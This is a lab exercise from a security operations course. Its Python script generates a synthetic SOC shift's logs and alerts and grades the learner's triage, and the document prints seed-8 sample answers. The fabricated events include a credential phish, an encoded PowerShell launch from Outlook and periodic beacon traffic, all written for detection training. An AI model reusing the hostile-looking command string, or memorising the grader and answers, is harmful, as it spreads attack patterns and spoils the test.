# Mission 14: Work a SOC shift: collect the logs and triage the alert queue

Module 14: Logging, SIEM and security operations

## Briefing

It's 12:00 UTC on Thursday, November 5, 2026 (05:00 in Phoenix), and you've just finished a night shift in Northstar's SOC. Jordan Lee (`jlee`) was at work on other cases, so this queue was yours alone, and Pat Walsh (`pwalsh`) takes over at 12:00. This Mission is its own example: the people and computers have the names you know, but some addresses differ, and its shift and its alerts aren't the ones in [Alert triage and the SOC workflow](14-04_alert-triage.md) (Lesson 14.4), and they aren't part of the break-in in Module 16. Before you hand over, you have to do what this module taught: make sure the logs you worked from were complete and trustworthy, triage every alert in the queue, and leave a handoff that leaves nothing unowned.

You have exactly what a real analyst would have: the collector's spool of everything it received during the shift, from six sources in five formats (the two domain controllers share one); the SIEM's alert queue; the asset list; and the change calendar. Nothing has been cleaned up for you.

Four traps are built in, all from this module. Delivery is at-least-once, so some lines arrived twice, and one alert in the queue fired twice on the same event. One source's clock is wrong, and an alert depends on it. One source stopped sending partway through the shift, and no alert told you. And the queue mixes real attacks with alerts that may turn out to be benign true positives or false positives; only the evidence separates them.

Your shift is generated from a seed you choose, so your logs, users, times and answers differ from everyone else's, and so do the verdicts: depending on the seed, the change record may not cover the admin change, the printer may probe a port its discovery doesn't use, and the early web traffic may really come before the sign-in. The playbook decides each one; the rule name doesn't. It's a set of files and a standard-library Python script: nothing touches a real system, and nothing is downloaded.

Plan for three to four hours for tasks 1 to 8, about half an hour more for `after.json` and the scores in task 7, and about one more hour for task 9, which uses the Wazuh lab you built in [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3), or the supplied files if your computer can't run it.

## Before you start

This Mission uses Lessons 14.1 to 14.6. It doesn't test the module's later lessons; without a Wazuh server, task 9 only borrows a file pack from one of them. Reread these if anything below is unfamiliar:

- [What to log and why](14-01_log-sources.md) (Lesson 14.1): sources, coverage and what each one can tell you.
- [The collection pipeline](14-02_log-pipeline.md) (Lesson 14.2): normalization, event time and ingestion time, at-least-once delivery, duplicates and silent sources.
- [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3): how a SIEM's alerts relate to the events beneath them.
- [Alert triage and the SOC workflow](14-04_alert-triage.md) (Lesson 14.4): priority, dispositions, escalation with evidence, and shift handoff.
- [Analyzing a phishing report](14-05_phishing-analysis.md) (Lesson 14.5): reading a credential phish in proxy and sign-in logs.
- [Automation and SOAR](14-06_soar.md) (Lesson 14.6): which of today's actions a playbook could have taken, and which needed you.
- [Programming fundamentals](../08_Scripting_automation_and_version_control/08-01_programming-basics.md) (Lesson 8.1) and [Working with data: CSV, JSON, regex and SQL](../08_Scripting_automation_and_version_control/08-03_data-formats.md) (Lesson 8.3): in task 4 you write a short Python script that reads JSON lines, parses log lines and writes JSON lines.
- Your terminal: the WSL2 Ubuntu 24.04 terminal from Module 1, or the Ubuntu lab guest. You need `python3` and `jq`; nothing in tasks 1 to 8 needs `sudo`.
- For task 9 only: the Wazuh 4.14.x server (not 5.0) and the `nslab-wsl` agent from Try it Parts 6 and 7 of [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3), running. Without that server, follow "If your computer can't run a VM" at the end.

If `jq --version` fails, install it once (it's the same tool as in [Working with data: CSV, JSON, regex and SQL](../08_Scripting_automation_and_version_control/08-03_data-formats.md) (Lesson 8.3)). This install is the only step in tasks 1 to 8 that needs `sudo`; it changes the system, so run it only in WSL2 or the lab guest:

**Linux**
```
# Install jq
sudo apt install jq
```

A snapshot is optional: Mission 14 changes nothing outside `~/mission-14`, so deleting that folder resets it. To start again from the same shift, rerun `make` with the same seed: it writes the same files every time.

**The playbook.** Northstar's SOC triages these rules this way. Northstar's own sites end in `.lab.test`. Every alert ends with exactly one verdict:

| Rule | Check | Verdict |
| --- | --- | --- |
| Sign-in from new location | Did the user submit a form to a non-Northstar site shortly before? | `escalate`, citing the submission and the sign-in |
| Admin group membership changed | Is there a change record for that person covering that time? | `close_btp` with the change ID, otherwise `escalate` |
| Port scan from inside | What is the source, and which ports? Does the asset list explain it? | `close_btp` if explained (the scan is real but expected), otherwise `escalate` |
| Web traffic before sign-in | Is the order real once every clock is corrected? | `close_fp` if not real, otherwise `escalate` |
| Office app started PowerShell | Did the host then make repeated connections to one outside address? | `escalate`, citing the event and the connections |
| Any rule | Did an earlier alert fire on the same event? | `duplicate`, naming that alert |

**Set up the shift.** Make a folder, save the script below as `mission14.py`, read it, then generate your shift with your own seed (any positive whole number other than 8). Every sample output below uses seed 8, the worked example; set `SEED` to your own number, because seed 8's answers are printed in this Mission. The seed 8 samples in this Mission came from Python 3.12.3 on Ubuntu 24.04 under WSL2. The script picks its values with Python's `random` module, which doesn't promise the same choices for a seed on every Python version, so a reviewer regenerating your seed should use the same version you did. First make the folder and work in it:

**Linux**

```bash
# Make the Mission folder and move into it
mkdir -p ~/mission-14 && cd ~/mission-14
```

Open `mission14.py` there in a text editor (for example `nano mission14.py`), paste the script shown below, save it and read it. Then generate your shift. If `python3` says it can't open `mission14.py`, you aren't in `~/mission-14` or the file isn't saved there yet.

**Linux**

```bash
# Choose your seed (8 reproduces the worked example)
SEED=8    # the worked example: use your own number
# Generate your shift from that seed into the folder state
python3 mission14.py make --seed "$SEED" --out state
```

`make` writes `state/spool.jsonl` (every delivery the collector received: `seq`, `received`, `source` and the `raw` line), `state/alerts.jsonl` (the queue; each alert names the spool `seq` it fired on), `state/context/assets.json`, `state/context/changes.json` and `state/scenario.json` (your seed and the shift times). A sample run with seed 8:

```text
wrote state: 153 deliveries from 6 sources, 6 alerts
```

The formats are simplified teaching formats, not exact copies of real ones. A real nftables log line is written by the kernel, with fields such as `SRC=`, `DST=` and `DPT=` after a prefix you choose. A real event 4728 names three things: the group in `TargetUserName`, the added account in `MemberName` and the admin who made the change in `SubjectUserName`. Here `TargetUser` is the account that was added, and the admin isn't recorded; on a real domain controller, check who made the change too.

Here is the script. Save it exactly as `mission14.py`:

```python
#!/usr/bin/env python3
"""Mission 14: work a SOC shift (teaching scenario).

  mission14.py make --seed N --out DIR     build a seeded shift in DIR
  mission14.py check DIR ANSWER.json       grade an answer, and after.json beside it

DIR/spool.jsonl is what Northstar's log collector received during the night shift,
08:00 to 12:00 UTC on 2026-11-05 (01:00 to 05:00 in Phoenix): one envelope per delivery,
{"seq", "received", "source", "raw"}, where raw is the line in the source's own format.
Delivery is at-least-once, so some lines arrive twice. DIR/alerts.jsonl is the SIEM's
alert queue; each alert names the spool seq it fired on. DIR/context/ holds the asset
list and change records. Standard library only. Nothing here touches a real system."""
import argparse, json, os, random, sys
from datetime import datetime, timedelta, timezone

DAY = datetime(2026, 11, 5, 8, 0, tzinfo=timezone.utc)
END = DAY + timedelta(hours=4)
STAFF = {'jlee': 'ws07', 'pwalsh': 'ws12', 'dana': 'ws03', 'jdoe': 'ws15',
         'mpatel': 'ws21', 'tgray': 'ws09', 'rkhan': 'ws18', 'lnovak': 'ws24'}
IP = {h: '10.20.30.%d' % int(h[2:]) for h in STAFF.values()}
PRINTER_IP = '10.20.40.15'
SITES = ['intranet.lab.test', 'docs.lab.test', 'billing.kestrel-lab.example',
         'updates.vendor.example', 'news.example']
PROGRAMS = ['chrome.exe started', 'teams.exe started', 'excel.exe opened report.xlsx',
            'svchost.exe started', 'onedrive.exe started']

def iso(t):
    return t.strftime('%Y-%m-%dT%H:%M:%SZ')

def raw(source, t, f):
    """Write one event in its source's own format, stamped with time t."""
    if source == 'fw01':
        return '<134>%s fw01 nft: action=%s src=%s dst=%s dport=%d' % (
            t.strftime('%b %e %H:%M:%S'), f['action'], f['src'], f['dst'], f['dport'])
    if source == 'edr':
        return json.dumps({'ts': int(t.timestamp() * 1000), 'host': f['host'],
                           'user': f['user'], 'detail': f['detail']})
    if source == 'idp':
        return '%s,%s,%s,%s' % (iso(t), f['user'], f['result'], f['ip'])
    if source == 'proxy01':
        return '%s user=%s method=%s host=%s status=%d' % (
            t.strftime('%Y-%m-%d %H:%M:%S'), f['user'], f['method'], f['host'], f['status'])
    return json.dumps({'TimeCreated': t.strftime('%Y-%m-%dT%H:%M:%S.000Z'), 'Computer': source,
                       'EventID': f['id'], 'TargetUser': f['user'], 'Group': f.get('group', '')})

def build(seed):
    rng = random.Random(seed)
    var = random.Random(seed * 7919 + 20)          # which playbook branch cases B, C and D take
    b_late, c_odd, d_real = (var.random() < 0.35 for _ in range(3))
    skew = -rng.randint(4, 9)                       # proxy01's clock runs this many minutes behind
    silent = rng.choice(['dc02', 'edr', 'fw01'])
    silent_from = DAY + timedelta(minutes=rng.randint(120, 170))
    u1, u2, u3, u4 = rng.sample(sorted(STAFF), 4)
    events = []                                     # (real time, source, fields, tag)
    def at(minute):
        return DAY + timedelta(minutes=minute, seconds=rng.randint(0, 59))
    def add(t, source, fields, tag=None):
        events.append((t, source, fields, tag))
    for source in ('fw01', 'edr', 'idp', 'proxy01', 'dc01', 'dc02'):
        pool = [u for u in sorted(STAFF) if source not in ('idp', 'proxy01') or u != u3]
        for _ in range(rng.randint(20, 30)):
            t, user = at(rng.randint(0, 235)), rng.choice(pool)
            if source == 'fw01':
                add(t, source, {'action': 'allow', 'src': IP[STAFF[user]], 'dport': 443,
                                'dst': '203.0.113.%d' % rng.randint(100, 199)})
            elif source == 'edr':
                add(t, source, {'host': STAFF[user], 'user': user, 'detail': rng.choice(PROGRAMS)})
            elif source == 'idp':
                add(t, source, {'user': user, 'result': 'success', 'ip': IP[STAFF[user]]})
            elif source == 'proxy01':
                add(t, source, {'user': user, 'method': 'GET', 'host': rng.choice(SITES), 'status': 200})
            else:
                add(t, source, {'id': 4624, 'user': user})
    # A: credential phish, then a sign-in from outside
    bad = 'portal.lab.test.%s.example' % rng.choice(['account-verify', 'secure-login', 'mfa-renew'])
    ta = at(rng.randint(20, 40))
    add(ta, 'proxy01', {'user': u1, 'method': 'GET', 'host': bad, 'status': 200})
    add(ta + timedelta(seconds=rng.randint(20, 40)), 'proxy01',
        {'user': u1, 'method': 'POST', 'host': bad, 'status': 302}, 'A-post')
    add(ta + timedelta(minutes=rng.randint(15, 40)), 'idp',
        {'user': u1, 'result': 'success', 'ip': '198.51.100.%d' % rng.randint(20, 90)}, 'A-signin')
    # B: an approved admin-group change
    tb, dc = at(rng.randint(30, 90)), rng.choice(['dc01', 'dc02'])
    add(tb, dc, {'id': 4728, 'user': u2, 'group': 'Domain Admins'}, 'B')
    # C: printer discovery that looks like a scan
    tc = at(rng.randint(50, 80))
    for i in range(8):
        add(tc + timedelta(seconds=3 * i), 'fw01', {'action': 'drop', 'src': PRINTER_IP,
            'dst': '10.20.30.%d' % rng.randint(2, 60), 'dport': (9100, 445 if c_odd else 515)[i % 2]}, 'C' if i == 0 else None)
    # D: a sign-in, then browsing that the slow proxy clock puts first
    td = at(rng.randint(5, 60))
    add(td, 'idp', {'user': u3, 'result': 'success', 'ip': IP[STAFF[u3]]})
    gap = timedelta(seconds=rng.randint(30, 90))    # d_real: the browsing really came first
    add(td - gap - timedelta(minutes=3) if d_real else td + gap, 'proxy01',
        {'user': u3, 'method': 'GET', 'host': 'intranet.lab.test', 'status': 200}, 'D')
    # E: Office starts PowerShell, then a beacon every 5 minutes
    te, c2 = at(rng.randint(60, 100)), '198.51.100.%d' % rng.randint(150, 199)
    host = STAFF[u4]
    add(te, 'edr', {'host': host, 'user': u4,
                    'detail': 'outlook.exe started powershell.exe -enc JABzAD0A'}, 'E')
    for i in range(6):
        add(te + timedelta(minutes=2 + 5 * i, seconds=rng.randint(0, 3)), 'fw01',
            {'action': 'allow', 'src': IP[host], 'dst': c2, 'dport': 443}, 'E-beacon')
    # deliver: delay, skew, silence, duplicates
    deliveries = []
    for t, source, f, tag in events:
        logged = t + timedelta(minutes=skew) if source == 'proxy01' else t
        received = t + timedelta(seconds=rng.randint(1, 30))
        if source == silent and received >= silent_from:
            continue
        deliveries.append([received, source, raw(source, logged, f), tag])
    dups = rng.sample([d for d in deliveries if d[3] is None], rng.randint(6, 9))
    dups += [d for d in deliveries if d[3] == 'B']
    for d in dups:
        again = d[0] + timedelta(seconds=rng.randint(60, 240))
        if not (d[1] == silent and again >= silent_from):
            deliveries.append([again, d[1], d[2], (d[3] + '-dup') if d[3] else None])
    deliveries.sort(key=lambda d: (d[0], d[1], d[2]))
    spool, seq_of = [], {}
    for n, (received, source, line, tag) in enumerate(deliveries, 1):
        spool.append({'seq': n, 'received': iso(received), 'source': source, 'raw': line})
        if tag:
            seq_of.setdefault(tag, []).append(n)
    chg = 'CHG-%d' % rng.randint(1100, 1999)
    changes = [{'id': chg, 'who': u2, 'what': 'temporary Domain Admins membership for DC patching',
                'start': iso(tb - timedelta(hours=3 if b_late else 0, minutes=0 if b_late else 20)),
                'end': iso(tb - timedelta(hours=1) if b_late else tb + timedelta(hours=2))},
               {'id': 'CHG-%d' % rng.randint(2000, 2999), 'who': u1, 'what': 'new monitor on ' + STAFF[u1],
                'start': iso(DAY - timedelta(days=1)), 'end': iso(DAY - timedelta(hours=20))}]
    assets = {h: {'type': 'workstation', 'user': u, 'ip': IP[h]} for u, h in STAFF.items()}
    assets['lab-printer'] = {'type': 'printer', 'ip': PRINTER_IP,
                             'note': 'network discovery on ports 9100 and 515 is enabled'}
    alerts = [('Sign-in from new location', {'user': u1}, 'A-signin'),
              ('Admin group membership changed', {'user': u2, 'host': dc}, 'B'),
              ('Port scan from inside', {'host': 'lab-printer'}, 'C'),
              ('Web traffic before sign-in', {'user': u3}, 'D'),
              ('Office app started PowerShell', {'user': u4, 'host': host}, 'E'),
              ('Admin group membership changed', {'user': u2, 'host': dc}, 'B-dup')]
    order = sorted(alerts, key=lambda a: seq_of[a[2]][0])
    queue, truth = [], {}
    for n, (rule, who, tag) in enumerate(order, 401):
        s = seq_of[tag][0]
        queue.append(dict({'id': 'A-%d' % n, 'rule': rule, 'event_seq': s}, **who))
        truth[tag] = 'A-%d' % n
    return {'spool': spool, 'alerts': queue, 'changes': changes, 'assets': assets,
            'skew': skew, 'silent': silent, 'seq_of': seq_of, 'truth': truth, 'chg': chg,
            'want': {'B': 'escalate' if b_late else 'close_btp', 'C': 'escalate' if c_odd else 'close_btp',
                     'D': 'escalate' if d_real else 'close_fp'}}

def make(seed, out):
    w = build(seed)
    os.makedirs(os.path.join(out, 'context'), exist_ok=True)
    with open(os.path.join(out, 'spool.jsonl'), 'w') as f:
        f.writelines(json.dumps(r) + '\n' for r in w['spool'])
    with open(os.path.join(out, 'alerts.jsonl'), 'w') as f:
        f.writelines(json.dumps(a) + '\n' for a in w['alerts'])
    json.dump(w['changes'], open(os.path.join(out, 'context', 'changes.json'), 'w'), indent=1)
    json.dump(w['assets'], open(os.path.join(out, 'context', 'assets.json'), 'w'), indent=1)
    json.dump({'seed': seed, 'shift_start': iso(DAY), 'shift_end': iso(END)},
              open(os.path.join(out, 'scenario.json'), 'w'), indent=1)
    print('wrote %s: %d deliveries from 6 sources, %d alerts' % (out, len(w['spool']), len(w['alerts'])))

def load_json(path, what):
    # Read one JSON file, or stop with a clear message instead of a traceback.
    def no_repeats(pairs):
        keys = [k for k, _ in pairs]
        for k in keys:
            if keys.count(k) > 1:
                raise ValueError('the key %s appears twice' % k)
        return dict(pairs)
    try:
        with open(path) as f:
            return json.load(f, object_pairs_hook=no_repeats)
    except OSError as e:
        sys.exit('check: cannot read the %s %s (%s)' % (what, path, e.strerror))
    except ValueError as e:
        sys.exit('check: the %s %s is not valid JSON: %s' % (what, path, e))

# --- after you close it: start ---
AFTER_KEYS = ('used', 'exposed', 'replace', 'not_known')

def after_read(path):
    """Read after.json. Returns (the object, None) or (None, what is wrong with the file)."""
    if not os.path.isfile(path):
        return None, 'after.json is missing: the four answers of "After you close it" are not there yet'
    try:
        with open(path, encoding='utf-8') as f:
            got = json.load(f)
    except (OSError, ValueError, RecursionError) as e:
        return None, 'after.json cannot be read as JSON: %s' % e
    if not isinstance(got, dict):
        return None, 'after.json must hold one JSON object with an entry for each case'
    return got, None

def after_grade(want, got):
    """want: {case: {'used': word, 'shown': [groups], 'known': names that exist, 'exposed': (must, may),
    'replace': (must, may), 'order': [groups], 'not_known': (must, may)}}. Returns one line for each problem."""
    bad = []
    def texts(x):
        return isinstance(x, list) and all(isinstance(v, (str, int)) and not isinstance(v, bool) for v in x)
    for case in sorted(got):
        if case not in want:
            bad.append('%s: this case does not need the four answers' % case)
    for case, w in want.items():
        g = got.get(case)
        if not isinstance(g, dict):
            bad.append('%s: the four answers are missing' % case)
            continue
        for key in AFTER_KEYS:
            if key not in g:
                bad.append('%s, %s: no answer' % (case, key))
        if 'used' in g:
            u = g['used'] if isinstance(g['used'], dict) else {}
            shown = u.get('shown_by')
            if u.get('answer') != w['used']:
                bad.append('%s, used: "%s" is not what the case shows (yes, no or not-known)' % (case, u.get('answer')))
            elif not texts(shown) or not shown or len(shown) > 8:
                bad.append('%s, used: shown_by must be a list of 1 to 8 entries' % case)
            elif [x for x in shown if x not in w['known']]:
                bad.append('%s, used: shown_by names something that does not exist here, or that holds no record of a use' % case)
            elif not all(set(shown) & set(group) for group in w['shown']):
                bad.append('%s, used: shown_by does not name everything that shows it' % case)
        for key, what in (('exposed', 'something was exposed that you do not name'), ('replace', 'an action is missing')):
            if key not in g:
                continue
            must, may = w[key]
            if not texts(g[key]) or len(set(g[key])) != len(g[key]):
                bad.append('%s, %s: must be a list of codes, each once' % (case, key))
                continue
            if set(must) - set(g[key]):
                bad.append('%s, %s: %s' % (case, key, what))
            extra = [x for x in g[key] if x not in must and x not in may]
            if extra:
                bad.append('%s, %s: nothing in the case supports %s' % (case, key, ', '.join(map(str, extra))))
            if key == 'replace' and not extra:
                place = [next(i for i, group in enumerate(w['order']) if x in group) for x in g[key]]
                if place != sorted(place):
                    bad.append('%s, replace: the order lets the attacker back in or loses evidence' % case)
        if 'not_known' in g:
            must, may = w['not_known']
            rows = g['not_known'] if isinstance(g['not_known'], list) else []
            if not rows or not all(isinstance(r, dict) and len(str(r.get('question', '')).split()) >= 4 and r.get('ask') for r in rows):
                bad.append('%s, not_known: must be a list of {"question": a whole question, "ask": a code}' % case)
            else:
                ask = [str(r['ask']) for r in rows]
                if set(must) - set(ask):
                    bad.append('%s, not_known: a question these files cannot answer is missing' % case)
                if [x for x in ask if x not in must and x not in may]:
                    bad.append('%s, not_known: %s cannot answer it, or you already have it' % (
                        case, ', '.join(x for x in ask if x not in must and x not in may)))
    return bad

def after_report(want, path):
    """Grade the file at path, print the result, and return True when all four questions are answered for every case."""
    got, wrong = after_read(path)
    bad = [wrong] if wrong else after_grade(want, got)
    for line in bad:
        print('FAIL after: ' + line)
    print('After you close it: %s' % ('the four answers hold for %d case%s' % (len(want), '' if len(want) == 1 else 's')
                                     if not bad else 'not finished'))
    return not bad
# --- after you close it: end ---

# The codes that close each kind of case, as task 7 explains them: (must be there, may be there)
CLOSE = {
    'A-signin': {'exposed': (('password', 'sessions', 'account-data'), ()),
                 'replace': (('save-lines', 'reset-account', 'end-sessions', 'check-additions', 'change-reused',
                              'block-page', 'block-address', 'search-logs'), ('remove-mail',)),
                 'not_known': (('app-logs',), ('owner', 'device', 'dc-log'))},
    'B': {'exposed': (('domain',), ('password', 'sessions', 'account-data', 'device')),
          'replace': (('save-lines', 'reset-account', 'end-sessions', 'remove-membership', 'check-additions',
                       'search-logs'), ()),
          'not_known': (('dc-log',), ('owner', 'change-owner', 'app-logs', 'device'))},
    'C': {'exposed': (('device',), ('neighbors',)),
          'replace': (('isolate', 'save-lines', 'copy-device', 'search-logs'), ('check-additions', 'rebuild')),
          'not_known': (('device',), ())},
    'E': {'exposed': (('password', 'sessions', 'account-data', 'device'), ('neighbors',)),
          'replace': (('isolate', 'save-lines', 'copy-device', 'reset-account', 'end-sessions', 'check-additions',
                       'other-accounts', 'remove-mail', 'block-address', 'search-logs', 'rebuild'), ('change-reused',)),
          'not_known': (('device',), ('owner', 'app-logs', 'dc-log'))}}
ORDER = [('isolate',), ('save-lines', 'copy-device'), ('reset-account',), ('end-sessions',),
         ('remove-membership', 'check-additions', 'change-reused', 'other-accounts', 'remove-mail', 'block-page',
          'block-address'), ('search-logs', 'rebuild')]
ASK = ('app-logs', 'dc-log', 'device', 'owner', 'change-owner', 'silent-source')

def after_want(w):
    """The four answers for this seed: each escalated alert except "Web traffic before sign-in"."""
    key = {r['seq']: (r['source'], r['raw']) for r in w['spool']}
    def seqs(tag):                                  # every delivery of the events behind a tag
        events = {key[s] for s in w['seq_of'][tag]}
        return [s for s in key if key[s] in events]
    tried = dict.fromkeys(e for e in key.values() if e[0] == 'fw01' and 'src=%s ' % PRINTER_IP in e[1])
    scan = [[s for s in key if key[s] == e] for e in tried]     # every connection of the scan, each a group of its own
    used = {'A-signin': ('yes', [seqs('A-post'), seqs('A-signin')]), 'B': ('not-known', [['dc-log']]),
            'C': ('no', scan), 'E': ('yes', [seqs('E'), seqs('E-beacon')])}
    sources = {'A-signin': ('proxy01', 'idp'), 'B': (key[w['seq_of']['B'][0]][0],), 'C': ('fw01',), 'E': ('edr', 'fw01')}
    want = {}
    for tag in sorted(CLOSE, key=lambda g: w['truth'][g]):
        if w['want'].get(tag, 'escalate') != 'escalate':
            continue
        must, may = CLOSE[tag]['not_known']
        if w['silent'] in sources[tag]:             # the case's own source stopped: a question of its own
            must += ('silent-source',)
        want[w['truth'][tag]] = dict(CLOSE[tag], used=used[tag][0], shown=used[tag][1], order=ORDER,
                                     known=set(key) | {s for s, _ in key.values()} | set(ASK),
                                     not_known=(must, may + ('silent-source',)))
    return want

def check(state, answer_file):
    scenario = load_json(os.path.join(state, 'scenario.json'), 'scenario file')
    if not isinstance(scenario, dict) or type(scenario.get('seed')) is not int:
        sys.exit('check: %s has no seed; rerun make' % os.path.join(state, 'scenario.json'))
    w = build(scenario['seed'])
    ans = load_json(answer_file, 'answer file')
    if not isinstance(ans, dict):
        sys.exit('check: %s must hold one JSON object, {...}, as task 6 shows' % answer_file)
    key = {r['seq']: (r['source'], r['raw']) for r in w['spool']}
    unique = len(set(key.values()))
    last = max(r['received'] for r in w['spool'] if r['source'] == w['silent'])
    problems = []
    def need(ok, text):
        if not ok:
            problems.append(text)
    need(ans.get('events') == unique, 'events: %s is not the number of unique events' % ans.get('events'))
    need(ans.get('duplicates') == len(w['spool']) - unique,
         'duplicates: %s is not the number of repeated deliveries' % ans.get('duplicates'))
    need(ans.get('silent_source') == w['silent'], 'silent_source: %s is not the source that went quiet' % ans.get('silent_source'))
    try:
        gap = abs((datetime.strptime(str(ans.get('silent_since') or ''), '%Y-%m-%dT%H:%M:%SZ')
                   - datetime.strptime(last, '%Y-%m-%dT%H:%M:%SZ')).total_seconds())
    except ValueError:
        gap = None
    need(gap is not None and gap <= 120, 'silent_since: give the time of its last delivery, as YYYY-MM-DDTHH:MM:SSZ')
    need(ans.get('skewed_source') == 'proxy01', 'skewed_source: %s is not the source with a wrong clock' % ans.get('skewed_source'))
    need(isinstance(ans.get('skew_minutes'), (int, float)) and abs(ans['skew_minutes'] - w['skew']) <= 1,
         'skew_minutes: %s is not that clock\'s offset (negative means behind)' % ans.get('skew_minutes'))
    got, t = ans.get('alerts', {}), w['truth']
    if not isinstance(got, dict):
        need(False, 'alerts: must be an object keyed by alert ID, like {"A-401": {...}}')
        got = {}
    for k in sorted(got):
        need(k in t.values(), 'alerts: %s is not an alert in the queue' % k)
        need(isinstance(got[k], dict), '%s: must be an object, like {"verdict": "..."}' % k)
    def entry(tag):
        a = got.get(t[tag])
        return a if isinstance(a, dict) else {}
    def verdict(tag, want):
        a = entry(tag)
        need(a.get('verdict') == want, '%s: verdict %s is wrong' % (t[tag], a.get('verdict')))
        return a
    def cites(a, tag):
        ev, wanted = a.get('evidence'), {key[s] for s in w['seq_of'][tag]}
        return isinstance(ev, list) and any(key.get(s) in wanted for s in ev if type(s) is int)
    a = verdict('A-signin', 'escalate')
    need(cites(a, 'A-post') and cites(a, 'A-signin'), '%s: evidence must cite the credential POST and the sign-in' % t['A-signin'])
    a = verdict('B', w['want']['B'])
    if w['want']['B'] == 'close_btp':
        need(w['chg'] in str(a.get('reason', '')), '%s: the reason must name the change record' % t['B'])
    verdict('C', w['want']['C'])
    verdict('D', w['want']['D'])
    a = verdict('E', 'escalate')
    need(cites(a, 'E') and cites(a, 'E-beacon'), '%s: evidence must cite the PowerShell event and a beacon connection' % t['E'])
    a = verdict('B-dup', 'duplicate')
    need(a.get('of') == t['B'], '%s: name the alert it duplicates' % t['B-dup'])
    for tag in sorted(t, key=lambda g: t[g]):       # every escalation, in queue order
        a = entry(tag)
        ev = a.get('evidence', [])
        if a.get('verdict') == 'escalate':
            need(isinstance(ev, list) and len(ev) <= 8 and all(type(s) is int and s in key for s in ev),
                 '%s: evidence must be a list of at most 8 spool seq numbers, the ones that prove it' % t[tag])
    for p in problems:
        print('FAIL ' + p)
    print('PASS' if not problems else 'problems found: %d' % len(problems))
    closed = after_report(after_want(w), os.path.join(os.path.dirname(answer_file), 'after.json'))
    print('Result: the triage %s, the four answers %s' % (
        'holds' if not problems else 'is not finished', 'hold' if closed else 'are not finished'))
    return closed and not problems

if __name__ == '__main__':
    p = argparse.ArgumentParser(description='Mission 14 shift scenario')
    sub = p.add_subparsers(dest='cmd', required=True)
    m = sub.add_parser('make')
    m.add_argument('--seed', type=int, required=True)
    m.add_argument('--out', required=True)
    c = sub.add_parser('check')
    c.add_argument('state')
    c.add_argument('answer')
    args = p.parse_args()
    if args.cmd == 'make':
        make(args.seed, args.out)
    else:
        sys.exit(0 if check(args.state, args.answer) else 1)
```

## Your tasks

Run every command from `~/mission-14`: in a new terminal, run `cd ~/mission-14` first, and if `state/` is missing, rerun `make` with your seed. Your outputs have the same shape as the seed 8 samples, with your own values. If `jq` reports that it can't open `state/spool.jsonl`, you're in the wrong folder or haven't run `make` yet.

1. **Meet the sources.** Print the first delivery from each source to see its format:

    **Linux**

    ```bash
    # Print the first raw delivery from each source, to see each format
    jq -s -r 'group_by(.source)[] | .[0] | "\(.source): \(.raw)"' state/spool.jsonl
    ```

    With seed 8 it printed:

    ```text
    dc01: {"TimeCreated": "2026-11-05T08:21:18.000Z", "Computer": "dc01", "EventID": 4624, "TargetUser": "jlee", "Group": ""}
    dc02: {"TimeCreated": "2026-11-05T08:08:55.000Z", "Computer": "dc02", "EventID": 4624, "TargetUser": "pwalsh", "Group": ""}
    edr: {"ts": 1793865830000, "host": "ws18", "user": "rkhan", "detail": "excel.exe opened report.xlsx"}
    fw01: <134>Nov  5 08:09:31 fw01 nft: action=allow src=10.20.30.24 dst=203.0.113.118 dport=443
    idp: 2026-11-05T08:20:35Z,lnovak,success,10.20.30.24
    proxy01: 2026-11-05 08:17:06 user=lnovak method=GET host=updates.vendor.example status=200
    ```

    `-s` reads the whole file into one array, `group_by(.source)` splits it into one array per source (sorted by name), `.[0]` takes each source's first delivery, `\(...)` puts a value into the string, and `-r` prints plain text instead of quoted JSON strings.

    For each source, write down where its event time is, what format and time zone it's in, and what's missing. (The firewall's syslog line has no year and no zone: assume 2026 and UTC, which is how Northstar configures it. The proxy's line has no zone either: it's meant to be UTC. The EDR's `ts` is Unix time in milliseconds: milliseconds since 1970-01-01 00:00 UTC, so divide by 1000 before you convert it.)

2. **Count the duplicates.** At-least-once delivery means a repeated `(source, raw)` pair is the same event delivered twice:

    **Linux**

    ```bash
    # Count all deliveries, the distinct ones (same source and raw line) and the duplicates
    jq -s '(length) as $n | (map([.source, .raw]) | unique | length) as $u | {deliveries: $n, unique: $u, duplicates: ($n - $u)}' state/spool.jsonl
    ```

    With seed 8 it printed:

    ```text
    {
      "deliveries": 153,
      "unique": 144,
      "duplicates": 9
    }
    ```

    `length` counts the deliveries, `map([.source, .raw])` turns each one into a pair, `unique` sorts the pairs and drops repeats, and `as $n` saves a value under a name for later in the filter.

3. **Check source health.** List each source's delivery count and its last delivery:

    **Linux**

    ```bash
    # Per source: how many deliveries and when the last one arrived
    jq -s -r 'group_by(.source)[] | "\(.[0].source)  \(length) deliveries, last \(map(.received) | max)"' state/spool.jsonl
    ```

    With seed 8 it printed:

    ```text
    dc01  21 deliveries, last 2026-11-05T11:54:49Z
    dc02  23 deliveries, last 2026-11-05T11:42:28Z
    edr  16 deliveries, last 2026-11-05T09:54:20Z
    fw01  37 deliveries, last 2026-11-05T11:51:14Z
    idp  26 deliveries, last 2026-11-05T11:53:10Z
    proxy01  30 deliveries, last 2026-11-05T11:43:03Z
    ```

    `map(.received) | max` picks the latest time. That works because every `received` time has the same form, so sorting them as text sorts them in time order.

    Which source went silent, and since when? What could you not have seen after that time? That's an open item for your handoff, not a footnote.

    On a few seeds (11 of the first 40,000) a quiet but healthy source's last delivery is earlier than the silent source's, and this method names the wrong one. If two sources both stop well before 12:00 and `check` rejects your `silent_source`, pick another seed and note the first one in your handoff.

4. **Normalize.** Write `normalize.py`, which reads `state/spool.jsonl`, drops repeated `(source, raw)` pairs (keep the first delivery's `seq` and `received`), parses each source's event time into UTC ISO form (`2026-11-05T08:03:50Z`) and its fields, and writes one JSON object per unique event to `events.jsonl`, with at least `seq`, `source`, `time`, `received` and the parsed fields. Your line count must equal the `unique` figure from task 2; if it doesn't, check that you compare the source and the raw line together and that no line failed to parse. Then measure each source's clock against the collector's:

    **Linux**

    ```bash
    # Per source: the median of event time minus arrival time in seconds (a big offset is a wrong clock)
    jq -s -r 'group_by(.source)[] | (map((.time | fromdateiso8601) - (.received | fromdateiso8601)) | sort) as $d | "\(.[0].source)  median offset \($d[$d | length / 2 | floor]) s"' events.jsonl
    ```

    With seed 8 and a correct `normalize.py` it printed:

    ```text
    dc01  median offset -17 s
    dc02  median offset -20 s
    edr  median offset -15 s
    fw01  median offset -12 s
    idp  median offset -17 s
